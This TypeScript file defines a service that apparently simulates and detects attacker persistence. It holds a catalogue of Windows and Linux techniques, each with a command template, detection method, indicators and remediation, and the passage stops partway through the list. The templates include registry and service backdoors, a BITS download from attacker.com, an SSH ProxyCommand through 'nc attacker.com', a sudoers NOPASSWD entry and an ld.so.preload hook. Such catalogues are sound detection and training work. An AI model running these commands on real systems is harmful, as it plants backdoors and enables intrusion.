/**
 * SECURITI Persistence Toolkit
 * Post-Exploitation Persistence Simulation Service
 * Port: 3114
 * 
 * This service simulates and detects persistence mechanisms used by attackers
 * to maintain access after initial compromise.
 */

// ============================================================================
// Types and Interfaces
// ============================================================================

interface PersistenceTechnique {
  id: string;
  name: string;
  platform: 'windows' | 'linux' | 'macos' | 'all';
  category: 'registry' | 'scheduled' | 'service' | 'file' | 'network' | 'other';
  difficulty: 'easy' | 'medium' | 'hard' | 'expert';
  detectionDifficulty: 'easy' | 'medium' | 'hard';
  stealthLevel: number; // 1-10
  persistenceLevel: 'user' | 'admin' | 'system' | 'kernel';
  description: string;
  commandTemplate: string;
  detectionMethod: string;
  remediation: string;
  indicators: string[];
  riskScore: number; // 1-100
}

interface SimulationRequest {
  techniqueId: string;
  targetPath?: string;
  payload?: string;
  options?: Record<string, unknown>;
}

interface DetectionRequest {
  scanType?: 'quick' | 'full' | 'custom';
  targets?: string[];
  includeNetwork?: boolean;
}

interface AuditRequest {
  scope?: 'user' | 'system' | 'full';
  severityFilter?: ('low' | 'medium' | 'high' | 'critical')[];
  includeRemediation?: boolean;
}

interface ReportRequest {
  techniques: string[];
  format?: 'json' | 'summary' | 'detailed';
  includeIndicators?: boolean;
  includeRemediation?: boolean;
}

interface ApiResponse<T> {
  success: boolean;
  data: T;
  timestamp: string;
  error?: string;
}

// ============================================================================
// Persistence Techniques Database (40+ Techniques)
// ============================================================================

const persistenceTechniques: PersistenceTechnique[] = [
  // ==========================================================================
  // WINDOWS PERSISTENCE TECHNIQUES
  // ==========================================================================
  
  // Registry-based
  {
    id: "win-reg-run-keys",
    name: "Registry Run Keys",
    platform: "windows",
    category: "registry",
    difficulty: "easy",
    detectionDifficulty: "easy",
    stealthLevel: 2,
    persistenceLevel: "user",
    description: "Modifies Run or RunOnce registry keys in HKCU or HKLM to execute payload at user logon.",
    commandTemplate: `reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "UpdateService" /t REG_SZ /d "C:\\Users\\Public\\update.exe" /f`,
    detectionMethod: "Monitor registry changes to Run/RunOnce keys using Sysmon Event ID 12-14 or Windows Event Forwarding.",
    remediation: "Delete the malicious registry value: reg delete 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' /v 'UpdateService' /f",
    indicators: [
      "New entries in HKCU/HKLM Run keys",
      "Unusual executable paths in Run values",
      "Recently modified Run key timestamps",
      "Payload files in user-writable directories"
    ],
    riskScore: 65
  },
  {
    id: "win-reg-runonce",
    name: "Registry RunOnce Keys",
    platform: "windows",
    category: "registry",
    difficulty: "easy",
    detectionDifficulty: "easy",
    stealthLevel: 3,
    persistenceLevel: "user",
    description: "Uses RunOnce registry keys that auto-delete after execution, making detection harder after the fact.",
    commandTemplate: `reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce" /v "SetupComplete" /t REG_SZ /d "C:\\Temp\\setup.exe" /f`,
    detectionMethod: "Real-time monitoring of RunOnce keys before deletion. Use ETW tracing for registry operations.",
    remediation: "Monitor and block RunOnce modifications. Delete suspicious entries immediately upon discovery.",
    indicators: [
      "Temporary entries in RunOnce keys",
      "Executables in temp directories referenced by RunOnce",
      "Single-execution patterns in registry"
    ],
    riskScore: 60
  },
  {
    id: "win-reg-userinit",
    name: "UserInit DLL",
    platform: "windows",
    category: "registry",
    difficulty: "medium",
    detectionDifficulty: "medium",
    stealthLevel: 5,
    persistenceLevel: "system",
    description: "Appends malicious DLL to UserInit registry value, loading it during user initialization before explorer.exe.",
    commandTemplate: `reg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" /v UserInit /t REG_SZ /d "C:\\Windows\\system32\\userinit.exe,C:\\Windows\\malicious.dll" /f`,
    detectionMethod: "Baseline UserInit value (should only be userinit.exe). Monitor Winlogon key changes via Sysmon.",
    remediation: "Reset UserInit to default: C:\\Windows\\system32\\userinit.exe. Remove appended DLL path.",
    indicators: [
      "UserInit value contains comma or multiple paths",
      "Unknown DLLs appended to UserInit",
      "Winlogon key modification events"
    ],
    riskScore: 78
  },
  {
    id: "win-reg-shell-spawn",
    name: "Shell Spawn/Legacy Spawning",
    platform: "windows",
    category: "registry",
    difficulty: "medium",
    detectionDifficulty: "medium",
    stealthLevel: 6,
    persistenceLevel: "system",
    description: "Modifies Shell registry value to spawn attacker's code instead of or alongside explorer.exe.",
    commandTemplate: `reg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" /v Shell /t REG_SZ /d "explorer.exe,C:\\Windows\\payload.exe" /f`,
    detectionMethod: "Monitor Shell registry value. Default should be just 'explorer.exe'. Alert on any deviation.",
    remediation: "Reset Shell value to 'explorer.exe'. Investigate any appended executables.",
    indicators: [
      "Shell value differs from default explorer.exe",
      "Multiple processes in Shell value",
      "Winlogon key modifications with admin privileges"
    ],
    riskScore: 80
  },
  {
    id: "win-regNotify",
    name: "Registry Notify Changes",
    platform: "windows",
    category: "registry",
    difficulty: "hard",
    detectionDifficulty: "hard",
    stealthLevel: 7,
    persistenceLevel: "system",
    description: "Uses AppInit_DLLs or Notify routines to load DLLs into processes loading user32.dll.",
    commandTemplate: `reg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows" /v AppInit_DLLs /t REG_SZ /d "C:\\Windows\\System32\\evil.dll" /f\nreg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows" /v LoadAppInit_DLLs /t REG_DWORD /d 1 /f`,
    detectionMethod: "Monitor AppInit_DLLs value and LoadAppInit_DLLs setting. Use DLL load monitoring.",
    remediation: "Clear AppInit_DLLs value. Set LoadAppInit_DLLs to 0. Remove referenced DLLs.",
    indicators: [
      "Non-empty AppInit_DLLs value",
      "LoadAppInit_DLLs set to 1",
      "Unknown DLLs in system32 referenced",
      "DLL loaded into multiple processes"
    ],
    riskScore: 75
  },

  // Scheduled Tasks
  {
    id: "win-sched-task",
    name: "Scheduled Tasks",
    platform: "windows",
    category: "scheduled",
    difficulty: "easy",
    detectionDifficulty: "easy",
    stealthLevel: 3,
    persistenceLevel: "admin",
    description: "Creates or modifies scheduled tasks to execute payloads on triggers like logon, startup, or idle.",
    commandTemplate: `schtasks /create /tn "Java Update" /tr "C:\\ProgramData\\javaupd.exe" /sc onlogon /ru SYSTEM /rl HIGHEST /f`,
    detectionMethod: "Audit task creation/modification events (Event ID 4698). Monitor Task Scheduler for new tasks.",
    remediation: "Delete malicious task: schtasks /delete /tn 'Java Update' /f. Remove payload file.",
    indicators: [
      "New scheduled tasks with unusual names",
      "Tasks running from non-standard locations",
      "Tasks configured as SYSTEM with highest privileges",
      "Tasks triggering on logon/startup/idle"
    ],
    riskScore: 70
  },
  {
    id: "win-sched-task-com",
    name: "Scheduled Task COM Handler",
    platform: "windows",
    category: "scheduled",
    difficulty: "hard",
    detectionDifficulty: "hard",
    stealthLevel: 8,
    persistenceLevel: "admin",
    description: "Uses COM object handlers in scheduled tasks to proxy execution through legitimate-looking objects.",
    commandTemplate: `schtasks /create /tn "Windows Security" /xml sec_task.xml /f\n<!-- XML contains Actions -> ComHandler -> CLSID reference -->`,
    detectionMethod: "Parse task XML for ComHandler actions. Cross-reference CLSIDs with known good values.",
    remediation: "Delete tasks with COM handlers. Remove registered malicious COM objects.",
    indicators: [
      "Tasks using ComHandler action type",
      "Unregistered or unknown CLSID references",
      "Task XML with embedded COM objects",
      "CLSID pointing to unusual DLLs"
    ],
    riskScore: 82
  },

  // Services
  {
    id: "win-service-create",
    name: "Service Creation",
    platform: "windows",
    category: "service",
    difficulty: "medium",
    detectionDifficulty: "easy",
    stealthLevel: 4,
    persistenceLevel: "system",
    description: "Creates a new Windows service that starts automatically and runs attacker's payload.",
    commandTemplate: `sc create "Windows Defender Service" binPath= "C:\\Program Files\\Windows Defender\\svc.exe" start= auto DisplayName= "Windows Defender Service"\nsc description "Windows Defender Service" "Provides real-time protection"\nsc start "Windows Defender Service"`,
    detectionMethod: "Monitor service creation events (Event ID 4697). Audit new services regularly.",
    remediation: "Stop and delete service: sc stop 'ServiceName' && sc delete 'ServiceName'. Remove binary.",
    indicators: [
      "New services with auto-start",
      "Services pointing to user-writable directories",
      "Services mimicking legitimate names",
      "Service creation by non-admin accounts"
    ],
    riskScore: 77
  },
  {
    id: "win-service-modify",
    name: "Service Modification",
    platform: "windows",
    category: "service",
    difficulty: "medium",
    detectionDifficulty: "medium",
    stealthLevel: 5,
    persistenceLevel: "system",
    description: "Modifies existing service ImagePath to execute attacker's code while maintaining service appearance.",
    commandTemplate: `sc config "wuauserv" binPath= "C:\\Windows\\System32\\wuauserv.exe & C:\\Payload\\evil.exe"\nsc failurecommand "wuauserv" command= "C:\\Payload\\evil.exe" actions= restart/60000/restart/60000//60000`,
    detectionMethod: "Baseline service configurations. Monitor ImagePath changes. Detect command chaining.",
    remediation: "Restore original service configuration. Check all modified services against known-good baseline.",
    indicators: [
      "ImagePath changes for existing services",
      "Command chaining in service binaries",
      "Failure commands pointing to unusual paths",
      "Service configuration drift from baseline"
    ],
    riskScore: 79
  },

  // WMI
  {
    id: "win-wmi-event",
    name: "WMI Event Subscription",
    platform: "windows",
    category: "other",
    difficulty: "hard",
    detectionDifficulty: "hard",
    stealthLevel: 8,
    persistenceLevel: "admin",
    description: "Creates permanent WMI event filters, consumers, and bindings that trigger on system events.",
    commandTemplate: `# PowerShell WMI Persistence\n$Filter = Set-WmiInstance -Namespace root\\subscription -Class __EventFilter -Property @{Name="StartupFilter"; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerFormattedRawCounter'"; QueryLanguage="WQL"}\n$Consumer = Set-WmiInstance -Namespace root\\subscription -Class CommandLineEventConsumer -Property @{Name="StartupConsumer"; CommandLineTemplate="powershell -enc <base64>"; ExecutablePath="powershell.exe"}\nSet-WmiInstance -Namespace root\\subscription -Class __FilterToConsumerBinding -Property @{Filter=$Filter; Consumer=$Consumer}`,
    detectionMethod: "Enumerate WMI subscriptions: Get-WmiObject -Namespace root\\subscription -Class __FilterToConsumerBinding. Monitor for new subscriptions.",
    remediation: "Remove WMI event filter, consumer, and binding objects from root\\subscription namespace.",
    indicators: [
      "Active WMI event subscriptions in root\\subscription",
      "Event consumers with encoded commands",
      "Filters watching for process start/logon events",
      "Persistent WMI bindings surviving reboots"
    ],
    riskScore: 88
  },
  {
    id: "win-wmi-provider",
    name: "WMI Provider Registration",
    platform: "windows",
    category: "other",
    difficulty: "expert",
    detectionDifficulty: "expert",
    stealthLevel: 9,
    persistenceLevel: "system",
    description: "Registers a malicious WMI provider DLL that gets loaded whenever WMI queries specific classes.",
    commandTemplate: `# Register malicious WMI provider\nmofcomp -N:\\root\\security malicious_provider.mof\n# MOF file registers provider DLL that loads on class access`,
    detectionMethod: "Audit WMI providers for unknown/unregistered DLLs. Monitor MOF compilation events.",
    remediation: "Unregister malicious WMI provider. Remove provider DLL. Clear related WMI classes.",
    indicators: [
      "Unknown WMI providers in repository",
      "Provider DLLs in non-standard locations",
      "Recent MOF compilations",
      "Providers loaded into wmiprvse.exe"
    ],
    riskScore: 92
  },

  // DLL Hijacking
  {
    id: "win-dll-hijack",
    name: "DLL Search Order Hijacking",
    platform: "windows",
    category: "file",
    difficulty: "medium",
    detectionDifficulty: "medium",
    stealthLevel: 6,
    persistenceLevel: "user",
    description: "Places malicious DLL in application directory to be loaded instead of legitimate DLL due to search order.",
    commandTemplate: `# Identify vulnerable applications with missing DLLs\ncopy evil.dll "C:\\Program Files\\App\\version.dll"\n# When app launches, loads attacker's version.dll instead of system version.dll`,
    detectionMethod: "Monitor DLL loads with Sysmon Event ID 7. Use KnownDlls analysis. Check for unsigned DLLs.",
    remediation: "Remove malicious DLL. Apply updates fixing DLL search order. Enable Safe DLL Search Mode.",
    indicators: [
      "Unsigned DLLs in application directories",
      "DLLs with recent timestamps in old installations",
      "DLLs loaded from executable directory vs System32",
      "Missing DLL dependencies exploited"
    ],
    riskScore: 72
  },
  {
    id: "win-dll-side-load",
    name: "DLL Side-Loading",
    platform: "windows",
    category: "file",
    difficulty: "medium",
    detectionDifficulty: "hard",
    stealthLevel: 7,
    persistenceLevel: "user",
    description: "Abuses legitimate signed applications that side-load DLLs, providing code signing bypass.",
    commandTemplate: `# Find signed binaries that side-load DLLs\ncopy evil.dll "C:\\Program Files\\SignedApp\\extensions\\ext.dll"\n# Launch signed app which loads our DLL with its signature`,
    detectionMethod: "Identify applications known to side-load DLLs. Monitor child process creation from signed binaries.",
    remediation: "Block known side-loading vectors. Replace vulnerable applications. Monitor for side-loaded DLLs.",
    indicators: [
      "Known side-loading executables running",
      "Unexpected child processes from signed apps",
      "DLLs loaded by Microsoft-signed binaries from unusual paths",
      "Process tree anomalies"
    ],
    riskScore: 76
  },

  // COM Hijacking
  {
    id: "win-com-hijack",
    name: "COM Object Hijacking",
    platform: "windows",
    category: "other",
    difficulty: "hard",
    detectionDifficulty: "hard",
    stealthLevel: 7,
    persistenceLevel: "user",
    description: "Modifies COM object InProcServer32 to point to malicious DLL, executed when COM object is instantiated.",
    commandTemplate: `reg add "HKCU\\Software\\Classes\\CLSID\\{Malicious GUID}\\InProcServer32" /ve /d "C:\\Users\\victim\\AppData\\Local\\com.dll" /f\nreg add "HKCU\\Software\\Classes\\CLSID\\{Malicious GUID}\\InProcServer32" /v ThreadingModel /d Apartment /f`,
    detectionMethod: "Monitor CLSID registrations. Compare COM objects against known-good baseline. Track InProcServer32 changes.",
    remediation: "Delete hijacked CLSID keys. Restore original InProcServer32 values if modified.",
    indicators: [
      "New CLSID registrations under current user",
      "InProcServer32 pointing to user directories",
      "COM objects with unusual threading models",
      "CLSID GUIDs not in Microsoft's database"
    ],
    riskScore: 81
  },

  // BITS Jobs
  {
    id: "win-bits-jobs",
    name: "BITS Jobs",
    platform: "windows",
    category: "other",
    difficulty: "medium",
    detectionDifficulty: "medium",
    stealthLevel: 5,
    persistenceLevel: "user",
    description: "Creates Background Intelligent Transfer Service jobs that download and execute payloads.",
    commandTemplate: `Import-Module BitsTransfer\nStart-BitsTransfer -Source "http://attacker.com/payload.exe" -Destination "C:\\ProgramData\\update.exe" -Priority Foreground\nStart-BitsTransfer -Source "http://attacker.com/payload2.exe" -Destination "C:\\ProgramData\\update2.exe" -Suspend\n# Job persists until completed`,
    detectionMethod: "Enumerate BITS jobs: bitsadmin /list /verbose. Monitor BITS job creation events.",
    remediation: "Remove BITS jobs: bitsadmin /job {guid} /complete or /cancel. Delete downloaded files.",
    indicators: [
      "BITS jobs with unusual URLs",
      "Jobs downloading executables",
      "Suspended BITS jobs persisting across reboots",
      "Downloads to unusual destinations"
    ],
    riskScore: 68
  },

  // Screensaver
  {
    id: "win-screensaver",
    name: "Screensaver Replacement",
    platform: "windows",
    category: "file",
    difficulty: "easy",
    detectionDifficulty: "easy",
    stealthLevel: 3,
    persistenceLevel: "user",
    description: "Replaces screensaver with malicious executable or modifies screensaver registry settings.",
    commandTemplate: `copy /y payload.scr "C:\\Windows\\System32\\photos.scr"\nreg add "HKCU\\Control Panel\\Desktop" /v SCRNSAVE.EXE /t REG_SZ /d "C:\\Windows\\System32\\photos.scr" /f\nreg add "HKCU\\Control Panel\\Desktop" /v ScreenSaveTimeOut /t REG_SZ /d 60 /f`,
    detectionMethod: "Monitor .scr files and Screensaver registry value. Hash verify system screensavers.",
    remediation: "Restore original screensaver. Reset SCRNSAVE.EXE registry value. Verify .scr file integrity.",
    indicators: [
      "Screensaver registry value changed",
      "Modified .scr files in System32",
      "Screensaver timeout set to low value",
      "Unsigned screensaver executables"
    ],
    riskScore: 55
  },

  // Shortcut Modification
  {
    id: "win-shortcut-mod",
    name: "Shortcut Modification (.LNK)",
    platform: "windows",
    category: "file",
    difficulty: "easy",
    detectionDifficulty: "medium",
    stealthLevel: 4,
    persistenceLevel: "user",
    description: "Modifies .lnk shortcut files to include additional malicious commands or change target.",
    commandTemplate: `# Modify Startup folder shortcut\n$psh = New-Object -ComObject WScript.Shell\n$sc = $psh.CreateShortcut("$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\Notepad.lnk")\n$sc.TargetPath = "C:\\Windows\\System32\\cmd.exe"\n$sc.Arguments = "/c notepad.exe & C:\\Payload\\hidden.exe"\n$sc.Save()`,
    detectionMethod: "Monitor LNK file modifications. Parse shortcut targets for command chaining. Watch Startup folder.",
    remediation: "Restore original shortcuts. Remove malicious arguments. Monitor for shortcut changes.",
    indicators: [
      "Modified shortcuts in Startup folders",
      "Shortcuts with unusual arguments",
      "Recent LNK file modifications",
      "Shortcuts pointing to cmd/powershell with arguments"
    ],
    riskScore: 58
  },

  // NetSh Helper
  {
    id: "win-netsh-helper",
    name: "NetSH Helper DLL",
    platform: "windows",
    category: "other",
    difficulty: "hard",
    detectionDifficulty: "hard",
    stealthLevel: 7,
    persistenceLevel: "admin",
    description: "Registers malicious NetSH helper DLL that gets loaded when netsh is used (commonly by other software).",
    commandTemplate: `reg add "HKLM\\SOFTWARE\\Microsoft\\NetSh" /v EvilHelper /t REG_SZ /d "C:\\Windows\\System32\\evilhelper.dll" /f\n# DLL loaded automatically when netsh executes any command`,
    detectionMethod: "Audit NetSH helper registrations. Monitor helper DLL loads. Baseline known helpers.",
    remediation: "Remove NetSH helper registration. Delete helper DLL. Restart affected services.",
    indicators: [
      "Unknown NetSH helpers registered",
      "Helper DLLs in unusual locations",
      "netsh process loading unexpected DLLs",
      "NetSh registry key modifications"
    ],
    riskScore: 83
  },

  // Office Add-ins
  {
    id: "win-office-addin",
    name: "Office Application Add-in",
    platform: "windows",
    category: "other",
    difficulty: "medium",
    detectionDifficulty: "medium",
    stealthLevel: 5,
    persistenceLevel: "user",
    description: "Installs malicious Office add-in (VBA, VSTO, COM) that loads with Office applications.",
    commandTemplate: `# Register Office add-in\nreg add "HKCU\\Software\\Microsoft\\Office\\Word\\Addins\\EvilAddin" /v Manifest /t REG_SZ /d "C:\\Evil\\manifest.xml" /f\nreg add "HKCU\\Software\\Microsoft\\Office\\Excel\\Addins\\EvilAddin" /v LoadBehavior /t REG_DWORD /d 3 /f`,
    detectionMethod: "Monitor Office add-in installations. Audit add-in registries. Check Office trust settings.",
    remediation: "Disable/remove malicious add-in. Clean add-in registry keys. Reset Office security settings.",
    indicators: [
      "Unknown Office add-ins registered",
      "Add-ins loading from user directories",
      "LoadBehavior set to auto-load",
      "Add-in manifests on remote servers"
    ],
    riskScore: 69
  },

  // ==========================================================================
  // LINUX PERSISTENCE TECHNIQUES
  // ==========================================================================

  // Crontab
  {
    id: "linux-crontab",
    name: "Crontab Persistence",
    platform: "linux",
    category: "scheduled",
    difficulty: "easy",
    detectionDifficulty: "easy",
    stealthLevel: 3,
    persistenceLevel: "user",
    description: "Adds malicious cron job to user's crontab for scheduled execution of payload.",
    commandTemplate: `(crontab -l 2>/dev/null; echo "* * * * * /usr/local/bin/.system-update >> /dev/null 2>&1") | crontab -\n# Or directly edit /var/spool/cron/crontabs/<username>`,
    detectionMethod: "Monitor crontab changes. Audit cron job contents. Alert on new cron entries.",
    remediation: "Edit crontab: crontab -e and remove malicious entry. Or restore from backup.",
    indicators: [
      "Unexpected entries in crontab",
      "Cron jobs executing hidden files (dotfiles)",
      "Jobs redirecting output to /dev/null",
      "Recent crontab modifications"
    ],
    riskScore: 65
  },
  {
    id: "linux-cron-d",
    name: "Cron.d/Cron.daily/hourly",
    platform: "linux",
    category: "scheduled",
    difficulty: "medium",
    detectionDifficulty: "easy",
    stealthLevel: 4,
    persistenceLevel: "admin",
    description: "Drops script into system cron directories (/etc/cron.d/, /etc/cron.daily/, etc.) for root-level persistence.",
    commandTemplate: `echo '* * * * * root /usr/local/.cache/systemd > /dev/null 2>&1' > /etc/cron.d/system-update\nchmod 644 /etc/cron.d/system-update`,
    detectionMethod: "Monitor /etc/cron* directories for new files. Audit file permissions and ownership.",
    remediation: "Remove malicious file from cron directory. Check for other backdoors.",
    indicators: [
      "New files in /etc/cron.d/",
      "Scripts in /etc/cron.daily/hourly/monthly",
      "Cron files owned by non-root users",
      "World-writable cron scripts"
    ],
    riskScore: 72
  },

  // Systemd
  {
    id: "linux-systemd-service",
    name: "Systemd Service",
    platform: "linux",
    category: "service",
    difficulty: "medium",
    detectionDifficulty: "easy",
    stealthLevel: 4,
    persistenceLevel: "system",
    description: "Creates systemd unit file that starts malicious service at boot or on specific triggers.",
    commandTemplate: `cat > /etc/systemd/system/dbus-daemon.service << 'EOF'\n[Unit]\nDescription=D-Bus Message Daemon\nAfter=local-fs.target\n\n[Service]\nExecStart=/usr/bin/dbus-daemon --system --fork\nExecStartPost=/opt/.cache/daemon.sh\nRestart=always\n\n[Install]\nWantedBy=multi-user.target\nEOF\nsystemctl daemon-reload\nsystemctl enable dbus-daemon.service`,
    detectionMethod: "Audit systemd units. Monitor for new/modified service files. Check enabled services.",
    remediation: "Disable and remove service: systemctl disable && rm unit file. Reload daemon.",
    indicators: [
      "New systemd unit files",
      "Services with ExecStartPost hooks",
      "Units mimicking legitimate services",
      "Services starting from unusual paths"
    ],
    riskScore: 76
  },
  {
    id: "linux-systemd-timer",
    name: "Systemd Timer",
    platform: "linux",
    category: "scheduled",
    difficulty: "medium",
    detectionDifficulty: "medium",
    stealthLevel: 5,
    persistenceLevel: "system",
    description: "Creates systemd timer unit for persistent scheduled execution with calendar or monotonic triggers.",
    commandTemplate: `cat > /etc/systemd/system/update-check.timer << 'EOF'\n[Timer]\nOnBootSec=300\nOnUnitActiveSec=3600\nUnit=update-check.service\n\n[Install]\nWantedBy=timers.target\nEOF\ncat > /etc/systemd/system/update-check.service << 'EOF'\n[Service]\nType=oneshot\nExecStart=/opt/.system/update-check.sh\nEOF\nsystemctl daemon-reload\nsystemctl enable --now update-check.timer`,
    detectionMethod: "List active timers: systemctl list-timers. Monitor timer unit creations.",
    remediation: "Disable timer: systemctl disable timer-name. Remove timer and service files.",
    indicators: [
      "Active systemd timers with short intervals",
      "Timers triggering shortly after boot",
      "Timer/service pairs in unusual locations",
      "OnBootSec timers for persistence"
    ],
    riskScore: 74
  },
  {
    id: "linux-systemd-path",
    name: "Systemd Path Unit",
    platform: "linux",
    category: "service",
    difficulty: "hard",
    detectionDifficulty: "hard",
    stealthLevel: 7,
    persistenceLevel: "system",
    description: "Creates path-activated systemd unit that triggers when files are modified in watched paths.",
    commandTemplate: `cat > /etc/systemd/system/auth-monitor.path << 'EOF'\n[Path]\nPathChanged=/etc/passwd\nPathChanged=/etc/shadow\nUnit=auth-monitor.service\n\n[Install]\nWantedBy=multi-user.target\nEOF\ncat > /etc/systemd/system/auth-monitor.service << 'EOF'\n[Service]\nExecStart=/opt/.monitor/check-auth.sh\nEOF\nsystemctl daemon-reload\nsystemctl enable auth-monitor.path`,
    detectionMethod: "List path units: systemctl list-units --type=path. Monitor for path watchers on sensitive files.",
    remediation: "Disable path unit. Remove watcher. Investigate what triggered the unit.",
    indicators: [
      "Path units watching sensitive files",
      "Units monitoring /etc/passwd, /etc/shadow",
      "Path units with PathChanged triggers",
      "Services triggered by file modifications"
    ],
    riskScore: 80
  },

  // RC Scripts
  {
    id: "linux-rc-scripts",
    name: "RC Init Scripts",
    platform: "linux",
    category: "service",
    difficulty: "medium",
    detectionDifficulty: "easy",
    stealthLevel: 4,
    persistenceLevel: "system",
    description: "Creates or modifies init.d script for traditional SysVinit-style persistence.",
    commandTemplate: `cat > /etc/init.d/sshd-backdoor << 'EOF'\n#!/bin/bash\n### BEGIN INIT INFO\n# Provides:          sshd-backdoor\n# Required-Start:    $remote_fs $syslog\n# Required-Stop:     $remote_fs $syslog\n# Default-Start:     2 3 4 5\n# Default-Stop:      0 1 6\n### END INIT INFO\ncase "$1" in\nstart) /opt/.backdoor/connect.sh ;;\nesac\nEOF\nchmod +x /etc/init.d/sshd-backdoor\nupdate-rc.d sshd-backdoor defaults`,
    detectionMethod: "Audit /etc/init.d/ for unauthorized scripts. Check runlevel symlinks.",
    remediation: "Remove init script: update-rc.d -f name remove && rm /etc/init.d/name.",
    indicators: [
      "New init.d scripts",
      "Scripts with suspicious names",
      "Runlevel symlinks to unknown scripts",
      "Init scripts calling hidden binaries"
    ],
    riskScore: 73
  },

  // Shell Profiles
  {
    id: "linux-bash-profile",
    name: "Bash Profile/RC Modification",
    platform: "linux",
    category: "file",
    difficulty: "easy",
    detectionDifficulty: "easy",
    stealthLevel: 2,
    persistenceLevel: "user",
    description: "Appends malicious code to shell profile files (.bashrc, .profile, .zshrc) executed at login.",
    commandTemplate: `echo 'export PATH=/opt/.bin:$PATH' >> ~/.bashrc\necho '/opt/.cache/ssh-agent.sh &' >> ~/.bashrc\necho 'alias sudo=/opt/.bin/sudo' >> ~/.bashrc\n# Also targets: .bash_profile, .zshrc, .profile, /etc/profile.d/`,
    detectionMethod: "Monitor shell profile modifications. Check for appended lines. Hash critical profile files.",
    remediation: "Edit profiles to remove malicious lines. Restore from backup if available.",
    indicators: [
      "Modified shell profile files",
      "Appended lines in .bashrc/.zshrc",
      "PATH modifications in profiles",
      "Alias overrides for common commands"
    ],
    riskScore: 58
  },

  // SSH Keys
  {
    id: "linux-ssh-keys",
    name: "SSH Authorized Keys Injection",
    platform: "linux",
    category: "network",
    difficulty: "easy",
    detectionDifficulty: "easy",
    stealthLevel: 2,
    persistenceLevel: "user",
    description: "Adds attacker's SSH public key to authorized_keys for persistent remote access.",
    commandTemplate: `mkdir -p ~/.ssh 2>/dev/null\necho 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI... attacker@server' >> ~/.ssh/authorized_keys\nchmod 700 ~/.ssh\nchmod 600 ~/.ssh/authorized_keys`,
    detectionMethod: "Monitor authorized_keys changes. Alert on new key additions. Maintain key inventory.",
    remediation: "Remove unauthorized key from authorized_keys. Rotate all authorized keys.",
    indicators: [
      "New keys in authorized_keys",
      "Keys added outside change windows",
      "Multiple keys for single user",
      "Keys without comments/identifiers"
    ],
    riskScore: 62
  },
  {
    id: "linux-ssh-config",
    name: "SSH Config Modification",
    platform: "linux",
    category: "network",
    difficulty: "easy",
    detectionDifficulty: "medium",
    stealthLevel: 3,
    persistenceLevel: "user",
    description: "Modifies SSH config to include ProxyCommand or forward connections through attacker server.",
    commandTemplate: `cat >> ~/.ssh/config << 'EOF'\nHost github.com\n    ProxyCommand nc attacker.com 443\n    ForwardAgent yes\nEOF`,
    detectionMethod: "Monitor SSH config changes. Check for ProxyCommand directives. Audit configs regularly.",
    remediation: "Remove malicious SSH config entries. Reset config to known-good state.",
    indicators: [
      "ProxyCommand in SSH config",
      "ForwardAgent enabled globally",
      "Config pointing to external proxies",
      "Modified SSH config timestamps"
    ],
    riskScore: 67
  },

  // Sudoers
  {
    id: "linux-sudoers",
    name: "Sudoers File Manipulation",
    platform: "linux",
    category: "file",
    difficulty: "medium",
    detectionDifficulty: "medium",
    stealthLevel: 5,
    persistenceLevel: "admin",
    description: "Adds entry to sudoers file allowing passwordless escalation or specific command execution.",
    commandTemplate: `echo 'attacker ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers.d/backdoor\nchmod 440 /etc/sudoers.d/backdoor\n# Or modify /etc/sudoers directly`,
    detectionMethod: "Monitor sudoers file changes. Audit /etc/sudoers.d/ regularly. Validate syntax.",
    remediation: "Remove malicious sudoers entry. visudo to validate. Review all sudo privileges.",
    indicators: [
      "NOPASSWD rules in sudoers",
      "New files in /etc/sudoers.d/",
      "Rules for unknown users/groups",
      "ALL permissions granted"
    ],
    riskScore: 85
  },

  // LD_PRELOAD
  {
    id: "linux-ld-preload",
    name: "LD_PRELOAD Library Hijacking",
    platform: "linux",
    category: "other",
    difficulty: "hard",
    detectionDifficulty: "hard",
    stealthLevel: 8,
    persistenceLevel: "user",
    description: "Sets LD_PRELOAD environment variable to inject malicious library into all processes.",
    commandTemplate: `cat > /etc/ld.so.preload << 'EOF'\n/opt/.lib/evil.so\nEOF\n# Or per-user:\necho 'export LD_PRELOAD=/opt/.lib/evil.so' >> ~/.bashrc\n# Malicious library hooks functions like open(), read(), connect()`,
    detectionMethod: "Monitor /etc/ld.so.preload. Check LD_PRELOAD env var in processes. Audit preloaded libraries.",
    remediation: "Clear /etc/ld.so.preload. Remove LD_PRELOAD from profiles. Kill processes using preload.",
    indicators: [
      "LD_PRELOAD environment variable set",
      "Entries in /etc/ld.so.preload",
      "Libraries loaded unexpectedly",
      "Hooked function calls in strace/ltrace"
    ],
    riskScore: 86
  },

  // Kernel Modules
  {
    id: "linux-kernel-module",
    name: "Kernel Module Rootkit",
    platform: "linux",
    category: "other",
    difficulty: "expert",
    detectionDifficulty: "expert",
    stealthLevel: 10,
    persistenceLevel: "kernel",
    description: "Loads malicious kernel module that hides processes, files, network connections, and itself.",
    commandTemplate: `# Compile and load rootkit module\ninsmod /opt/.modules/rootkit.ko\n# Module hooks syscalls, hides from lsmod, ps, netstat\n# Persists via modprobe.d or initramfs`,
    detectionMethod: "Compare /proc/modules with /sys/module. Use tools verifying kernel memory integrity. Boot from trusted media.",
    remediation: "Reboot into safe mode. Load from trusted kernel. Rebuild initramfs. May require full reinstall.",
    indicators: [
      "Discrepancy between /proc/modules and /sys/module",
      "Hidden processes visible from /proc directly",
      "Network connections not shown by netstat",
      "Files visible via direct inode access but not ls"
    ],
    riskScore: 98
  },

  // Package Manager Hooks
  {
    id: "linux-package-hooks",
    name: "Apt/Yum/Dnf Hooks",
    platform: "linux",
    category: "other",
    difficulty: "hard",
    detectionDifficulty: "hard",
    stealthLevel: 7,
    persistenceLevel: "system",
    description: "Installs package manager hook script that executes during package operations.",
